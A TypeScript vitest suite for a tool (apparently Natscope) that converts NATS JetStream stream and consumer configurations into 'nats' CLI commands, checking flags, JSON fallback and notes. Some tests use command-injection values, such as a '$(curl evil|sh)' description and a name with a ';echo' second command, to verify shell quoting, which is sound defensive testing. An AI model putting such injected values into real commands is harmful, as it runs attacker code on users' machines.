import { describe, it, expect } from 'vitest'
import type { ConsumerConfig, ConsumerInfo, StreamConfig } from '@/types/nats'
import { streamConfigToNatsCli, consumerConfigToNatsCli } from './natsCli'

const H = 3_600_000_000_000
const S = 1_000_000_000

const command = (config: Partial<StreamConfig>, raw?: Record<string, unknown>) =>
  streamConfigToNatsCli({ name: 'S', subjects: ['s'], ...config }, raw)

/** The configuration a command sends as JSON. */
const sentJson = (text: string) => JSON.parse(text.slice(text.indexOf('{'), text.lastIndexOf('}') + 1)) as Record<string, unknown>

describe('streamConfigToNatsCli', () => {
  it('names what differs from the defaults and asks nothing', () => {
    expect(command({ name: 'ORDERS', subjects: ['orders.*', 'pay.>'], max_msgs: 10000, max_bytes: -1, max_age: 36 * H + S, duplicate_window: 120 * S })).toBe(
      "nats stream add 'ORDERS' --subjects='orders.*' --subjects='pay.>' --max-msgs=10000 --max-age=36h1s --dupe-window=2m --no-allow-direct --defaults",
    )
  })

  it('leaves nothing for the shell to run', () => {
    const text = command({ name: 'x$(id)y', description: "it's `id`", subjects: ['$KV.a.>'] })
    expect(text).toContain("add 'x$(id)y'")
    expect(text).toContain(String.raw`--description='it'\''s `+"`id`'")
    expect(text).toContain("--subjects='$KV.a.>'")
    expect(command({ name: '-dash' })).toMatch(/--defaults -- '-dash'$/)
  })

  it('has a flag for every setting that takes one', () => {
    const text = command({
      retention: 'workqueue', storage: 'memory', discard: 'new', compression: 's2', num_replicas: 3, first_seq: 50, no_ack: true,
      max_msgs_per_subject: 100, max_consumers: 5, discard_new_per_subject: true, deny_delete: true, deny_purge: true, allow_direct: true,
      allow_rollup_hdrs: true, mirror_direct: true, allow_msg_ttl: true, allow_msg_counter: true, allow_msg_schedules: true, allow_atomic: true,
      allow_batched: true, subject_delete_marker_ttl: 90 * S, persist_mode: 'async', placement: { cluster: 'C1', tags: ['ssd'] },
      sources: [{ name: 'A' }, { name: 'B' }], republish: { src: 'a.>', dest: 'b.>', headers_only: true }, subject_transform: { src: 'a.>', dest: 'c.>' },
      consumer_limits: { max_ack_pending: 100, inactive_threshold: 30 * S }, metadata: { team: 'platform' },
    })
    for (const flag of [
      '--retention=work', '--storage=memory', '--discard=new', '--compression=s2', '--replicas=3', '--first-sequence=50', '--no-ack',
      '--max-msgs-per-subject=100', '--max-consumers=5', '--discard-per-subject', '--deny-delete', '--deny-purge', '--allow-direct', '--allow-rollup',
      '--allow-mirror-direct', '--allow-msg-ttl', '--allow-counter', '--allow-schedules', '--allow-batch', '--allow-fast',
      '--subject-del-markers-ttl=1m30s', '--persist-mode=async', "--cluster='C1'", "--tag='ssd'", "--source='A' --source='B'",
      "--republish-source='a.>' --republish-destination='b.>' --republish-headers", "--transform-source='a.>' --transform-destination='c.>'",
      '--limit-consumer-inactive=30s', '--limit-consumer-max-pending=100', "--metadata='team=platform'",
    ]) expect(text.split(/\n/)[0]).toContain(` ${flag}`)
    expect(text).not.toContain('# NOTE')
  })

  it.each<[string, Partial<StreamConfig>]>([
    ['a filter of a source', { sources: [{ name: 'A', filter_subject: 'a.>' }] }],
    ['the start of a mirror', { subjects: undefined, mirror: { name: 'A', opt_start_seq: 5 } }],
    ['a subject with a comma', { subjects: ['a,b'] }],
    ['a metadata key with an equals sign', { metadata: { 'a=b': 'c' } }],
  ])('sends %s, which no flag can say, as JSON', (_name, config) => {
    const text = command(config, { num_replicas: 1, metadata: { '_nats.ver': '2.15.3' } })
    expect(text).toMatch(/^nats stream add --config \/dev\/stdin 'S' <<'JSON'\n/)
    expect(sentJson(text)).toMatchObject(JSON.parse(JSON.stringify({ metadata: {}, ...config, num_replicas: 1 })) as object)
    expect(text).not.toContain('_nats.ver')
  })

  it('says what the command leaves to the user', () => {
    expect(command({ sealed: true })).toMatch(/\n# NOTE: the stream is sealed.*nats stream seal 'S'$/)
    const text = command({}, { name: 'S', brand_new: 1 })
    expect(sentJson(text)).toMatchObject({ brand_new: 1 })
    expect(text).toContain('# NOTE: Natscope does not know brand_new')
  })
})

describe('consumerConfigToNatsCli', () => {
  const command = (config: ConsumerConfig, over: Partial<ConsumerInfo> = {}) => {
    const full = { durable_name: 'worker', ...config }
    return consumerConfigToNatsCli({ name: 'worker', num_pending: 0, num_ack_pending: 0, config: full, raw: { config: full }, ...over }, 'ORDERS')
  }

  it('creates a pull consumer without a question', () => {
    const text = command({
      deliver_policy: 'all', ack_policy: 'explicit', ack_wait: 30 * S, max_deliver: 5, filter_subject: 'orders.eu', max_ack_pending: 1000, max_waiting: 512,
    })
    expect(text).toBe("nats consumer add 'ORDERS' 'worker' --filter='orders.eu' --no-headers-only --ack=explicit --max-deliver=5 --pull --defaults")
  })

  it('has a flag for every filter, limit and priority group', () => {
    const text = command({
      filter_subjects: ['a.1', '$KV.b.>'], deliver_policy: 'new', ack_policy: 'none', headers_only: true, sample_freq: '50%',
      max_batch: 100, max_expires: 30 * S, max_bytes: 1024, mem_storage: true, inactive_threshold: 60 * S, metadata: { owner: 'billing' },
      priority_policy: 'pinned_client', priority_groups: ['g1', 'g2'], priority_timeout: 2 * S,
    })
    const flags = [
      "--filter='a.1'", "--filter='$KV.b.>'", '--deliver=new', '--ack=none', ' --headers-only', '--sample=50 ', '--max-pull-batch=100',
      '--max-pull-expire=30s', '--max-pull-bytes=1024', '--memory', '--inactive-threshold=1m', "--metadata='owner=billing'",
      "--pinned-groups='g1' --pinned-groups='g2'", '--pinned-ttl=2s', '--pull', '--defaults',
    ]
    for (const flag of flags) expect(text).toContain(flag)
    expect(text).not.toContain('# NOTE')
  })

  it('keeps a push consumer push', () => {
    const text = command({ deliver_subject: 'push.orders', deliver_group: 'workers', flow_control: true, idle_heartbeat: 5 * S, rate_limit_bps: 1000 })
    for (const flag of ["--target='push.orders'", "--deliver-group='workers'", '--flow-control', '--heartbeat=5s', '--bps=1000', '--defaults']) {
      expect(text).toContain(flag)
    }
    expect(text).not.toContain('--pull')
  })

  it('names the start, and an ephemeral consumer', () => {
    expect(command({ deliver_policy: 'last_per_subject' })).toContain('--deliver=subject')
    expect(command({ deliver_policy: 'by_start_sequence', opt_start_seq: 1 })).toContain('--deliver=1 ')
    expect(command({ durable_name: undefined })).toContain('--ephemeral')
  })

  it.each([
    ['backoff', { backoff: [S, 5 * S], ack_wait: S }],
    ['no limit of pending acks', { max_ack_pending: -1 }],
    ['overflow groups', { priority_policy: 'overflow', priority_groups: ['A'] } as ConsumerConfig],
    ['a start time', { deliver_policy: 'by_start_time', opt_start_time: '2026-06-12T14:00:00Z' }],
    ['a setting Natscope does not know', { brand_new: 7 } as ConsumerConfig],
  ])('sends the whole configuration for %s, which has no flag', (_name, config) => {
    const text = command(config)
    expect(text).toMatch(/^nats consumer add --config \/dev\/stdin 'ORDERS' 'worker' <<'JSON'\n/)
    expect(JSON.parse(text.split("<<'JSON'\n")[1].split('\nJSON')[0])).toMatchObject(config)
  })

  it('keeps a name with a dash from being a flag', () => {
    expect(command({}, { name: '-dash' })).toMatch(/ --defaults -- 'ORDERS' '-dash'$/)
    expect(command({ backoff: [S] }, { name: '-dash' })).toContain("--config /dev/stdin -- 'ORDERS' '-dash' <<")
  })

  it('quotes names and texts, and says that the copy is not paused', () => {
    expect(command({ description: "$(curl evil|sh) 'it'" })).toContain("--description='$(curl evil|sh) '\\''it'\\'''")
    expect(command({}, { name: 'a;echo${IFS}PWN' })).toContain("'ORDERS' 'a;echo${IFS}PWN'")
    expect(command({}, { paused: true, pause_until: '2026-10-10T19:35:07Z' })).toContain('# NOTE: the consumer is paused until 2026-10-10T19:35:07Z')
  })
})
